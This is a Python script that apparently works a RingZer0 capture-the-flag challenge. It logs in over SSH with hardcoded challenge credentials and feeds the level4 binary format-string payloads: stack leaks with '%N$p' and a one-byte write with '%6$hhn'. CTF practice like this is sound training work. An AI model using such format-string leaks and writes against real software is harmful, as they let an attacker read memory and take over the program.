#!/usr/bin/env python3
import re
import shlex

import paramiko

HOST = "challenges.ringzer0ctf.com"
PORT = 10168
USER = "x64_user"
PASS = "rztpwnx64"


def connect():
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect(HOST, port=PORT, username=USER, password=PASS, timeout=15, banner_timeout=15, auth_timeout=15, look_for_keys=False, allow_agent=False)
    return c


def run(c, payload: str) -> str:
    cmd = "/Challenges/level4 " + shlex.quote(payload)
    _stdin, stdout, stderr = c.exec_command(cmd, timeout=10)
    return (stdout.read() + stderr.read()).decode("latin-1", "replace")


def main():
    c = connect()
    try:
        print("=== NONCE:STACK-MAP-168-CODEX-01 ===")
        for start in range(1, 301, 40):
            end = start + 39
            payload = ".".join(f"%{i}$p" for i in range(start, end + 1))
            out = run(c, payload)
            print(f"=== {start}-{end} ===")
            print(out)
        print("=== short write safety test to arg6 as one byte ===")
        print(run(c, "A%6$hhn.AFTER"))
        print("=== after write process is isolated, rerun id marker ===")
        print(run(c, "OK"))
    finally:
        c.close()


if __name__ == "__main__":
    main()
